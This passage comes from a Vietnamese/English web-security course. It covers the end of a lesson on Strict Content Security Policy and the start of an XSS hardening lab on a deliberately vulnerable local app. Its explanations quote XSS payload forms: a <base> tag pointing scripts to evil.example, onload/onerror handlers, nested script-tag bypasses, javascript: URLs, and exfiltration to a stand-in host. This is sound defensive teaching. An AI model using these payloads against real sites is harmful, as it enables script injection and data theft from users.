  <li><strong>Nghiên cứu vượt CSP danh sách tên miền diện rộng (Weichselbaum và cộng sự, Google, ACM CCS 2016 — <em>"CSP Is Dead, Long Live CSP!"</em>):</strong> cuộc rà soát quy mô lớn cho thấy các chính sách CSP dựa trên danh sách tên miền trên web thực tế thường xuyên sụp đổ trước endpoint JSONP và thư viện gadget có sẵn trên CDN được tin cậy — mở đường cho chuẩn <strong>Strict CSP</strong> (<code>'nonce-...'</code> / <code>'sha256-...'</code> + <code>'strict-dynamic'</code> + <code>object-src 'none'</code> + <code>base-uri 'none'</code>) mà cả ngành dùng ngày nay.</li>
</ul>

<div class="note-ct">
  <p><strong>Hai bài học thật từ một dự án sinh viên đang chạy production (áp thẳng vào VPS của bạn):</strong></p>
  <p><strong>1. Sự cố Content-Type khi tải tệp lên R2 (14/11/2026):</strong> trong một đợt rà soát (tái hiện được trên MinIO lab, chưa thấy dấu hiệu khai thác trên production), hai luồng tạo URL ký sẵn (presigned URL) lên Cloudflare R2 đã ký nguyên <code>Content-Type</code> do client khai báo mà không qua chốt kiểm <code>assertSafeUploadType</code> — cho phép tải tệp chủ động như HTML, SVG, JavaScript vào chung bucket media. <strong>Liên hệ trực tiếp với CSP:</strong> nếu CSP của bạn dùng kiểu danh sách tên miền và tin tưởng tên miền media hoặc <code>'self'</code> trong <code>script-src</code>, chỉ một tệp JS/HTML/SVG người dùng tải lên là biến chính tên miền tin cậy của bạn thành công cụ vượt CSP! Hạ kiểu tệp về <code>application/octet-stream</code> (xem <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a> và khoá <a href="/courses/object-storage">Object Storage</a>), tách tệp người dùng tải lên sang tên miền sandbox riêng, ĐỒNG THỜI dùng Strict CSP bằng Nonce sẽ bịt kín lỗ hổng từ cả hai phía.</p>
  <p><strong>2. Bài học proxy cho API bên thứ ba (02/07/2026):</strong> tính năng chọn ảnh GIF ban đầu gọi thẳng GIPHY từ trình duyệt bằng khoá <code>NEXT_PUBLIC_GIPHY_API_KEY</code> gắn sẵn lúc build và bị lỗi khi thiếu hoặc bị thu hồi khoá. Khi chuyển toàn bộ lời gọi API bên thứ ba đi qua một tuyến proxy ở backend (<code>/api/v1/gifs</code>), dự án giải quyết một công đôi việc: vừa giữ khoá bí mật an toàn trên server (xem <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>), VỪA giúp trình duyệt không phải mở thêm tên miền ngoài trong <code>connect-src</code> — giữ <code>connect-src 'self'</code> gọn và chặt tối đa!</p>
</div>

<h4>CSP nối với phần còn lại của Chương 2 và cả khoá như thế nào</h4>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Phòng tuyến XSS chính (Bài 2.1 – 2.3)</div><div class="lz-nsub">Thoát ký tự theo ngữ cảnh (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">2.1</a>), viết React/Next.js an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">2.2</a>) và DOMPurify/<code>sanitize-html</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">2.3</a>) ngăn lỗi XSS hình thành ngay từ gốc.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Bài này — Strict CSP &amp; Report-Only (Bài 2.4)</div><div class="lz-nsub">Lớp phòng thủ thứ hai do trình duyệt cưỡng chế: nonce/hash + <code>'strict-dynamic'</code>, Trusted Types, báo cáo vi phạm và triển khai dần.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Lab Chương 2 &amp; Mốc dự án 2 (Bài 2.5)</div><div class="lz-nsub">Kết hợp mã hoá đầu ra, làm sạch HTML và Strict CSP trên một ứng dụng thực hành trong <a href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">Bài 2.5</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Header, Cookie &amp; Giám sát liên quan</div><div class="lz-nsub">Clickjacking &amp; <code>frame-ancestors</code> (<a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a>), HSTS / <code>nosniff</code> / <code>Referrer-Policy</code> (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4</a>), cookie <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2</a>) và ghi log bảo mật an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1</a>).</div></div></div>
</div>

<h3>8. Cách làm đúng vs. Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</h3>
<table>
  <thead>
    <tr>
      <th>Cách trông có vẻ an toàn (CHƯA ĐỦ)</th>
      <th>Vì sao vẫn bị vượt qua / hỏng</th>
      <th>Cách làm ĐÚNG</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>script-src 'self' 'unsafe-inline'</code></td>
      <td>Cho phép mọi thẻ <code>&lt;script&gt;</code> và <code>&lt;img onerror=...&gt;</code> kẻ xấu chèn vào chạy tự do.</td>
      <td>Bỏ <code>'unsafe-inline'</code>; dùng <code>'nonce-...'</code> động theo request hoặc <code>'sha256-...'</code> tĩnh + <code>'strict-dynamic'</code>.</td>
    </tr>
    <tr>
      <td><code>script-src 'self' https://cdn.jsdelivr.net https://*.googleapis.com</code></td>
      <td>CDN công cộng chứa endpoint JSONP và gadget AngularJS cho chạy JavaScript từ chính tên miền được phép.</td>
      <td>Chuyển sang Strict CSP (<code>'nonce-...' 'strict-dynamic'</code>) thay cho danh sách tên miền.</td>
    </tr>
    <tr>
      <td><code>default-src 'self'; script-src 'nonce-...' 'strict-dynamic'</code> (thiếu <code>base-uri</code> / <code>object-src</code>)</td>
      <td><code>default-src</code> KHÔNG bao phủ <code>base-uri</code> nên thẻ <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code> bẻ lái được script có nonce; thiếu <code>object-src 'none'</code> hở lối plugin.</td>
      <td>Luôn khai báo tường minh <code>object-src 'none'; base-uri 'none'; frame-ancestors 'none'</code>.</td>
    </tr>
    <tr>
      <td>Sinh nonce 1 lần lúc khởi động server hoặc lưu cache HTML chứa nonce ở nginx/CDN</td>
      <td>Mọi người dùng nhận cùng một chuỗi nonce; kẻ xấu tự đọc rồi dùng lại trong Stored XSS.</td>
      <td>Sinh nonce 128-bit mới cho mỗi response động (không cache dùng chung), hoặc dùng mã băm SHA-256 cho trang tĩnh.</td>
    </tr>
    <tr>
      <td>Đặt CSP trong thẻ <code>&lt;meta http-equiv="Content-Security-Policy"&gt;</code></td>
      <td>Không hỗ trợ <code>frame-ancestors</code>, <code>report-uri</code>, <code>report-to</code>, <code>Report-Only</code> và <code>sandbox</code>.</td>
      <td>Gửi CSP qua HTTP response header từ Express, Next.js, Spring Boot hoặc nginx.</td>
    </tr>
    <tr>
      <td>Dùng CSP để thay thế hoàn toàn việc thoát ký tự / sanitise</td>
      <td>CSP không chặn được chèn HTML giả mạo (form đăng nhập giả), trích dữ liệu qua CSS hay lỗi logic trong script tin cậy.</td>
      <td>Luôn vá tận gốc XSS bằng encode/sanitise trước; dùng CSP làm lớp phòng thủ thứ hai.</td>
    </tr>
    <tr>
      <td>Bật <code>Report-Only</code> mãi mãi mà không xem log hay chuyển sang Enforce</td>
      <td>Hệ thống chỉ ghi nhận báo cáo chứ mã XSS thật vẫn chạy trót lọt trên máy người dùng.</td>
      <td>Rà log Report-Only, sửa hết lỗi của app, chuyển sang <code>Content-Security-Policy</code> chặn thật và đặt cảnh báo đột biến.</td>
    </tr>
    <tr>
      <td>Cho phép script bên thứ ba qua CSP (nonce hoặc danh sách tên miền) trên trang nhạy cảm mà không có SRI</td>
      <td>CSP không phát hiện được khi nội dung tệp script tin cậy bị sửa lén (kiểu tấn công chuỗi cung ứng Magecart) — đã được cấp phép thì mã sửa xong vẫn chạy bình thường.</td>
      <td>Khoá script bên thứ ba bằng Subresource Integrity (<code>integrity="sha384-..." crossorigin="anonymous"</code>), hoặc tự host và kiểm soát chặt script trên trang thanh toán/đăng nhập.</td>
    </tr>
  </tbody>
</table>

<h3>9. Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Một chủ sở hữu duy nhất cho mỗi tuyến:</strong> tài liệu kiến trúc quy định rõ tầng ứng dụng (Next.js/Express/Spring) hay reverse proxy (nginx/Cloudflare) giữ quyền phát <code>Content-Security-Policy</code> để không bao giờ xảy ra hai header CSP đá nhau trên production.</li>
  <li><strong>Cổng ngâm Report-Only chuẩn hoá:</strong> mọi PR siết chặt CSP đều ra mắt ở chế độ <code>Content-Security-Policy-Report-Only</code> trước (staging → production trong 1–2 tuần), đổ báo cáo về bộ thu thập (hoặc Sentry/Datadog) đã gắn bộ lọc nhiễu extension và che token trên URL.</li>
  <li><strong>SRI hoặc tự host trên trang nhạy cảm:</strong> script bên thứ ba trên trang thanh toán, đăng nhập hay quản trị bắt buộc phải có mã kiểm tra toàn vẹn Subresource Integrity (<code>integrity=</code>) — hoặc được tự host và kiểm soát chặt quy trình triển khai — vì riêng CSP không phát hiện được script tin cậy bị sửa nội dung.</li>
  <li><strong>Cảnh báo khi vi phạm tăng đột biến:</strong> lượng báo cáo <code>script-src</code> hay <code>connect-src</code> vọt lên bất thường sẽ bắn cảnh báo ngay vào kênh trực sự cố / AppSec — hoặc bản deploy mới quên gắn nonce, hoặc đang có người dò/khai thác XSS thật trên production!</li>
  <li><strong>Rào chắn tự động trong CI:</strong> test tích hợp gọi vào các tuyến HTML chính (kể cả trang lỗi 404) để khẳng định header <code>Content-Security-Policy</code> có mặt, chứa <code>object-src 'none'</code> và <code>base-uri 'none'</code>, không chứa <code>'unsafe-inline'</code> đứng một mình hay <code>'unsafe-eval'</code>, và hai lần gọi liên tiếp trả về hai chuỗi nonce khác nhau.</li>
</ul>

<h3>10. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>Vì sao chính sách CSP liệt kê tên miền như <code>script-src 'self' https://ajax.googleapis.com</code> vẫn bị coi là yếu, và Strict CSP khắc phục ra sao?</strong><br><em>Trả lời ngắn:</em> các CDN công cộng và tên miền bên thứ ba lớn có sẵn endpoint JSONP và thư viện cũ (như AngularJS) có thể bị lợi dụng làm gadget để chạy JavaScript tuỳ ý ngay trên tên miền hợp lệ. Strict CSP thay danh sách tên miền bằng <code>'nonce-...'</code> sinh mới theo từng request (hoặc mã băm <code>'sha256-...'</code>) kết hợp <code>'strict-dynamic'</code>, <code>object-src 'none'</code> và <code>base-uri 'none'</code>.</li>
  <li><strong>Giả sử một trang đặt <code>default-src 'self'; script-src 'nonce-xyz' 'strict-dynamic'</code>. Kẻ xấu có lỗi chèn HTML VẪN có thể vượt qua bằng cách nào?</strong><br><em>Trả lời ngắn:</em> <code>default-src</code> không áp dụng cho <code>base-uri</code>. Kẻ xấu chèn thẻ <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code> trước thẻ <code>&lt;script src="/app.js" nonce="xyz"&gt;</code> hợp lệ của trang. Vì thẻ script vẫn có đúng nonce, trình duyệt tải và chạy luôn <code>https://evil.example/app.js</code>! Cách vá: luôn thêm tường minh <code>base-uri 'none'</code> (và <code>object-src 'none'</code>).</li>
  <li><strong>Bạn sẽ triển khai Strict CSP lên một ứng dụng web cũ đang chạy nhiều năm mà không làm sập trải nghiệm người dùng như thế nào?</strong><br><em>Trả lời ngắn:</em> Không bao giờ bật chặn ngay từ đầu. Kiểm kê và gỡ inline handler/<code>eval</code>, bật chính sách mục tiêu ở chế độ <code>Content-Security-Policy-Report-Only</code> kèm <code>report-to</code>/<code>report-uri</code> + <code>'report-sample'</code>, lọc nhiễu extension trình duyệt, sửa sạch lỗi hợp lệ của app, bật Enforce mức nền đồng thời chạy Strict Nonce/Hash song song ở <code>Report-Only</code>, rồi mới nâng lên Enforce hoàn toàn kèm test hồi quy trong CI.</li>
  <li><strong>Khi nào chọn CSP nonce, khi nào chọn CSP hash, và vì sao lưu cache trang HTML có chứa nonce lại nguy hiểm?</strong><br><em>Trả lời ngắn:</em> Dùng <strong>nonce</strong> (ngẫu nhiên ≥ 128 bit, mới trên từng HTTP response) cho trang SSR dựng động không cache dùng chung; dùng <strong>hash</strong> (<code>'sha256-...'</code>) cho trang tĩnh/SSG lưu cache trên nginx hoặc CDN. Cache một trang HTML chứa nonce khiến mọi người dùng nhận chung một mã nonce, kẻ xấu chỉ cần tự mở trang đọc lấy nonce rồi nhét vào payload Stored XSS.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy lần lượt Demo 1, 2 và 3 trên máy bạn rồi đọc kỹ từng dòng kết quả:<br><code>node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code><br><code>node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code><br><code>node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</code></li>
    <li>Mở <code>chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code>, xem hàm <code>buildStrictNonceCsp()</code> và tự kiểm chứng vì sao <code>/static/legacy.js</code> bị chặn ở Phần A và vì sao thêm đúng 1 dấu cách ở cuối lại làm hỏng mã băm SHA-256 ở Phần B.</li>
    <li>Chạy bộ test hồi quy: <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> (xác nhận <code>tests 6</code>, <code>pass 6</code>, <code>fail 0</code>).</li>
    <li>Mở <code>chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> và viết thêm <strong>Test số 7</strong> dùng <code>buildStrictNonceCsp()</code> cùng <code>evaluateCsp()</code> với <code>kind: 'connect'</code> để chứng minh: (a) <code>fetch</code> tới <code>https://labflow.local</code> (<code>pageOrigin === origin</code>) được <strong>cho phép</strong>, còn (b) rò rỉ dữ liệu tới <code>https://baways.example</code> bị <strong>chặn</strong> bởi <code>connect-src 'self'</code>. Chạy lại <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> in ra <code>tests 7</code>, <code>pass 7</code>, <code>fail 0</code>, và bạn tự giải thích được trong một câu vì sao chỉ viết <code>default-src 'self'</code> vẫn không chặn được lỗi bẻ lái bằng thẻ <code>&lt;base&gt;</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Content Security Policy (Chính sách Bảo mật Nội dung)</span><span class="v">Header phản hồi HTTP quy định danh sách nguồn, nonce hoặc mã băm được trình duyệt cho phép chạy script và tải tài nguyên.</span></div>
  <div class="kv"><span class="k">Strict CSP (CSP chặt)</span><span class="v">Thiết kế CSP hiện đại dựa trên nonce động hoặc mã băm hash kèm <code>'strict-dynamic'</code>, <code>object-src 'none'</code> và <code>base-uri 'none'</code> thay cho danh sách tên miền mong manh.</span></div>
  <div class="kv"><span class="k">Nonce (Số dùng một lần)</span><span class="v">Chuỗi ngẫu nhiên an toàn mật mã (≥ 128 bit) sinh mới cho từng phản hồi HTTP để cấp phép các thẻ <code>&lt;script&gt;</code> hợp lệ.</span></div>
  <div class="kv"><span class="k">Script Hash (Mã băm script <code>sha256-...</code>)</span><span class="v">Giá trị băm mật mã Base64 khớp từng byte UTF-8 của đoạn script nội tuyến, phù hợp với trang HTML tĩnh hoặc được cache.</span></div>
  <div class="kv"><span class="k">'strict-dynamic' (Tin cậy lan truyền động)</span><span class="v">Từ khoá CSP Level 3 cho phép script đã xác thực bằng nonce/hash tạo thêm script con động, đồng thời bỏ qua danh sách tên miền và <code>'self'</code>.</span></div>
  <div class="kv"><span class="k">Report-Only (Chế độ chỉ báo cáo)</span><span class="v">Header <code>Content-Security-Policy-Report-Only</code> chỉ ghi nhận và gửi báo cáo vi phạm mà không chặn tài nguyên, dùng để triển khai dần an toàn.</span></div>
  <div class="kv"><span class="k">Trusted Types (Kiểu Tin cậy)</span><span class="v">Cơ chế CSP trên trình duyệt (<code>require-trusted-types-for 'script'</code>) buộc các hố DOM nguy hiểm như <code>innerHTML</code> chỉ nhận đối tượng đã qua chính sách duyệt thay vì chuỗi thô.</span></div>
  <div class="kv"><span class="k">Subresource Integrity — SRI (Toàn vẹn tài nguyên phụ)</span><span class="v">Thuộc tính HTML <code>integrity="sha384-..."</code> xác minh tệp script hoặc CSS tải từ bên thứ ba chưa bị chỉnh sửa nội dung — bổ sung cho CSP vốn không kiểm tra toàn vẹn tệp ngoài.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>CSP là <strong>lớp phòng thủ thứ hai do trình duyệt cưỡng chế</strong> chống XSS (CWE-79 / A05:2025 Injection) — không bao giờ thay thế thoát ký tự hay làm sạch HTML, nhưng chặn đứng thiệt hại khi có lỗ lọt qua.</li>
  <li>CSP theo danh sách tên miền thường xuyên bị vượt qua bằng JSONP, gadget trên CDN công cộng hoặc tệp tải lên ngay trên <code>'self'</code>; hãy nhắm tới <strong>Strict CSP</strong> (<code>'nonce-...'</code> hoặc <code>'sha256-...'</code> + <code>'strict-dynamic'</code>).</li>
  <li>Luôn khai báo tường minh <code>object-src 'none'</code>, <code>base-uri 'none'</code> và <code>frame-ancestors 'none'</code> vì <code>default-src</code> <strong>không</strong> bao phủ <code>base-uri</code>, <code>form-action</code> hay <code>frame-ancestors</code>.</li>
  <li>Sinh nonce ngẫu nhiên an toàn mật mã ≥ 128 bit mới cho <strong>mỗi</strong> trang HTML động (tuyệt đối không cache trang chứa nonce ở nginx/CDN); dùng mã băm SHA-256 cho trang tĩnh.</li>
  <li>Triển khai CSP theo từng giai đoạn bằng <code>Content-Security-Policy-Report-Only</code> + <code>report-to</code>/<code>report-uri</code>, lọc bỏ nhiễu extension, bảo vệ endpoint thu báo cáo, và chỉ bật Enforce khi lỗi hợp lệ của app đã về 0.</li>
  <li>Khoá các quy tắc CSP bằng test hồi quy tự động trong CI, kết hợp <strong>Trusted Types</strong> cùng <code>connect-src</code> / <code>img-src</code> / <code>form-action</code> chặt để giảm và phát hiện rò rỉ dữ liệu, đồng thời bảo vệ script bên thứ ba trên trang nhạy cảm bằng <strong>SRI</strong> hoặc tự host.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Mẫu cấu hình Strict CSP chuẩn production, các bẫy directive hay gặp, hướng dẫn nonce/hash và checklist triển khai dần.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Content Security Policy (CSP)</span><span class="lc-sub">Tài liệu tham chiếu đầy đủ từng chỉ thị CSP, quy tắc đánh giá của trình duyệt, Report-Only và Reporting-Endpoints.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting/content-security-policy" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Content Security Policy</span><span class="lc-sub">Phân tích góc nhìn kẻ tấn công khi tìm cách vượt cấu hình CSP yếu kèm phòng lab thực hành trực tiếp trên trình duyệt.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">
  <span class="lc-ico">🧼</span>
  <span class="lc-body"><span class="lc-title">Bài trước: 2.3 — Làm sạch HTML và Markdown</span><span class="lc-sub">Ôn lại DOMPurify, sanitize-html, mXSS và cách làm sạch HTML phối hợp với CSP thành phòng thủ nhiều lớp.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 2.5 — Lab Chương 2 + Mốc dự án 2</span><span class="lc-sub">Vận dụng đồng thời mã hoá đầu ra, làm sạch HTML và Strict CSP vào ứng dụng thực hành và dự án cuối khoá của bạn.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.5 — 🧪 Lab 2: XSS & Strict CSP + 🛠 Milestone 2|||2.5 — 🧪 Lab 2: XSS & Strict CSP + 🛠 Mốc dự án 2",
      slug: "sec-2-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Thực hành tổng hợp phá, vá và viết test hồi quy cho 4 lớp lỗ hổng XSS và CSP của Chương 2 (Stored/Reflected/DOM XSS, React/Next.js, Markdown/HTML sanitisation, Strict CSP) và hoàn thành Mốc dự án 2.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.5 · Lab &amp; Project Milestone 2</span>
<h2>Break, harden, and lock down a 4-bug web app against XSS — then build your project's XSS &amp; CSP Shield</h2>
<p class="lead">Across <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a> through <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>, you studied Stored/Reflected/DOM XSS, React and Next.js escape hatches, HTML/Markdown sanitisation, and Strict Content Security Policy (CSP) one chapter piece at a time. In a real codebase, those four surfaces sit side by side on the very same page. In this lab, you will run a deliberately vulnerable local Node.js mini-app (<strong>CampusNotes</strong>), reproduce four realistic XSS chains on your own machine, patch every root cause, grade your fixes against a 10-point automated test suite, and ship <strong>Project Milestone 2</strong> on the course-long topic you chose in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a>.</p>

<div class="callout warn"><strong>Ethical boundary &amp; OWASP scope:</strong> every exploit and regression test in this lab runs strictly inside an isolated local Node.js process and an in-memory SQLite database on your own machine — never against live websites or anything outside <code>127.0.0.1</code>, per <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a>. This lab integrates <strong>A05:2025 Injection</strong> (previously <strong>A03:2021</strong>, covering <strong>CWE-79</strong> Cross-site Scripting) and <strong>A02:2025 Security Misconfiguration</strong> (previously <strong>A05:2021</strong>, covering weak CSP headers).</div>

<h3>Scenario &amp; sprint ticket: hardening CampusNotes before campus beta</h3>
<p>Imagine a familiar university project (SWP391) or OJT internship sprint: your team just finished <strong>CampusNotes</strong>, a student study-notes and Q&amp;A portal where students search notes, leave comments, display an author profile link with SEO metadata rendered on the server (SSR), and write formatted study summaries in Markdown. Functional demos passed smoothly, and launch is scheduled for Monday. During a pre-release security review, your tech lead opens a high-priority hardening ticket because four distinct XSS doors — plus a weak CSP header that fails to catch any of them — are wide open on the same page.</p>
<p>Picture CampusNotes like a campus study hall with four bulletin-board stations and one security guard at the main door. The first clerk pins student search terms and comment cards straight onto the official notice board without putting them inside plain-text frames (Stored, Reflected, and DOM XSS). The second clerk lets authors hand over trick clickable plaques (<code>javascript:</code>), extra backstage passes (<code>{...extraProps}</code>), and unsealed JSON-LD parcels that burst right out of their <code>&lt;script&gt;</code> envelope. The third clerk tries to censor Markdown notes with a tiny one-pass scissors rule (a broken regex) and then glues raw HTML badges back on afterward. And the security guard at the door (CSP) wears a sign that says "let any handwritten script inside and let anyone mail data anywhere" (<code>'unsafe-inline'</code> and <code>default-src *</code>).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-5-lab-a1.webp" alt="Illustration of a four-layer XSS and CSP hardening pipeline protecting a web application: context-aware encoding, React/Next.js URL and JSON-LD guards, allowlist HTML/Markdown sanitisation, and a Strict CSP nonce shield."></p>
<p><em>Above:</em> the four XSS defence stations you will build across CampusNotes in this lab — context-aware output encoding and safe DOM text sinks, React/Next.js URL/prop/JSON-LD guards, an allowlist Markdown-to-HTML sanitisation pipeline, and a Strict CSP nonce shield with safe violation reporting.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Search, comments &amp; hash banner — Three kinds of XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>)</div><div class="lz-nsub"><code>renderSearchAndCommentsUnsafe</code> interpolates <code>rawQuery</code> (Reflected XSS), SQLite comments saved via parameterized SQL (Stored XSS), and <code>location.hash</code> into a simulated <code>innerHTML</code> sink (DOM-based XSS).</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Author card &amp; SSR SEO — React/Next.js escape hatches (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>)</div><div class="lz-nsub"><code>renderAuthorCardUnsafe</code> accepts an obfuscated <code>&#92;tJaVaScRiPt:</code> URL in <code>href</code>, spreads untrusted <code>extraProps</code> (smuggling <code>onClick</code> and <code>dangerouslySetInnerHTML</code>), and embeds raw <code>JSON.stringify</code> inside <code>&lt;script type="application/ld+json"&gt;</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Markdown study notes — Broken regex, post-mutation &amp; DOM Clobbering (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>)</div><div class="lz-nsub"><code>renderMarkdownNoteUnsafe</code> falls for nested <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>, <code>&lt;details open ontoggle=...&gt;</code>, Markdown <code>[label](javascript:...)</code> links, <code>&lt;a id="APP_CONFIG"&gt;</code> DOM Clobbering, and a post-sanitise <code>{{BADGE}}</code> HTML injection.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">HTTP response header — Weak CSP fails as second line (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>)</div><div class="lz-nsub"><code>buildWeakCspHeader</code> ships <code>default-src *</code>, <code>'unsafe-inline'</code>, <code>'unsafe-eval'</code>, a JSONP-bypassable host allowlist, and no <code>base-uri</code> or <code>object-src</code> — letting injected scripts run and exfiltrate data to <code>https://baways.example</code>.</div></div></div>
</div>

<h3>Numbered lab requirements</h3>
<p>Work through these six requirements in order on your local machine (Node.js 22.13+ runs <code>node:sqlite</code> without extra flags; Node 22.5–22.12 requires <code>--experimental-sqlite</code>). Everything uses pure built-in Node.js modules with an in-memory SQLite database, so it runs identically on macOS, Linux, and Windows with zero npm installs.</p>
<ol>
  <li><strong>Reproduce all four XSS &amp; CSP failures locally:</strong> run <code>01-starter-lo-hong.mjs</code> and confirm you see the live Reflected <code>&lt;svg onload=...&gt;</code>, the Stored <code>&lt;img onerror=...&gt;</code> coming straight out of parameterized SQLite, the DOM <code>innerHTML</code> sink, the obfuscated <code>JaVaScRiPt:</code> link, the smuggled React props, the <code>&lt;/script&gt;</code> JSON-LD breakout, the reassembled <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code>, the post-mutation <code>{{BADGE}}</code> injection, and all four weak-CSP bypasses. Notice why XSS stays critical even when session cookies are marked <code>HttpOnly</code>: through <strong>Session Riding</strong>, injected JavaScript simply calls authenticated APIs using the victim's own browser cookies (no need to read <code>document.cookie</code>).</li>
  <li><strong>Patch Stored, Reflected, and DOM XSS (<code>renderSearchAndCommentsSafe</code>):</strong> keep original raw text untouched inside SQLite (no double-encoding on write), HTML-encode user strings strictly at output time (<code>&amp;</code>, <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code>), and route <code>location.hash</code> into a simulated text-node sink (<code>domNoticeTextNode</code>). Because this lab runs in pure Node.js without a browser DOM, Test #2 checks that <code>renderedHtmlPreview</code> equals the exact escaped string with zero live HTML tags — in real browser code, you must write directly to <code>el.textContent = decodeURIComponent(location.hash.slice(1))</code> (wrapped in <code>try/catch</code>), never <code>innerHTML</code>.</li>
  <li><strong>Lock down React/Next.js escape hatches (<code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>):</strong> preprocess URLs according to WHATWG URL rules (trim leading/trailing C0 control chars and spaces, strip ASCII tab/LF/CR anywhere), allow only <code>http:</code>, <code>https:</code>, <code>mailto:</code>, safe single-slash relative paths (<code>/^&#92;/(?![/&#92;&#92;])/</code>, blocking both <code>//</code> and <code>/&#92;</code>), and simple <code>#anchor</code> fragments; filter <code>extraProps</code> through a strict allowlist (<code>className</code>, <code>title</code>, <code>aria-label</code>); add <code>target="_blank"</code> and <code>rel="noopener noreferrer"</code> to external links; and escape <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code>, <code>U+2028</code>, and <code>U+2029</code> inside JSON-LD while keeping valid JSON.</li>
  <li><strong>Fix the Markdown &amp; HTML sanitisation pipeline (<code>renderMarkdownNoteSafe</code>):</strong> convert Markdown to HTML <em>first</em>, pass the HTML through an allowlist sanitiser (allowing only safe formatting tags and <code>&lt;a href&gt;</code> validated by <code>safeHref</code> with <code>rel="noopener noreferrer ugc nofollow"</code>), strip all <code>id</code>/<code>name</code>/<code>style</code>/<code>on*</code> attributes in your lab helper to block DOM Clobbering and event handlers (in production DOMPurify, use <code>SANITIZE_NAMED_PROPS: true</code> to auto-prefix <code>id</code>/<code>name</code> with <code>user-content-</code>, or <code>FORBID_ATTR: ['id', 'name']</code> to strip them outright), and return immediately with <strong>zero post-sanitise string mutations</strong>.</li>
